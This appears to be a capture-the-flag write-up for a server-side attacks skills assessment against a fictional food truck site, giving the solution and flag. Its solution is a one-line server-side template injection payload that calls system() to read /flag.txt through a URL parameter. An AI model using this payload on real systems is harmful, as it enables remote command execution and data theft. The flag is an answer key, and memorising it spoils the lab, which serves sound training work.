---
icon: shield-halved
noIndex: true
---


# Skills assessment

## Skills Assessment

### Scenario

The food truck company `Flavor Fusion Express` tasked you to perform a security assessment of its newly launched website, created to enhance customer outreach and streamline online ordering. While the site aims to improve user engagement and brand presence, the company is particularly concerned about potential server-side vulnerabilities that could compromise sensitive business data, order information, or administrative functionality. Your task is to evaluate the backend infrastructure, configuration, and server logic for weaknesses that an attacker could exploit. Try to utilize the various techniques you learned in this module to identify and exploit vulnerabilities found in the web application.

<details>

<summary>Apply what you have learned in this module to obtain the flag.</summary>

{% code overflow="wrap" %}
```bash
api=http://truckapi.htb/index.php?id={{['cat${IFS}/flag.txt']|map('system')}}
```
{% endcode %}

* HTB{3b8e2b940775e0267ce39d7c80488fc8}

</details>
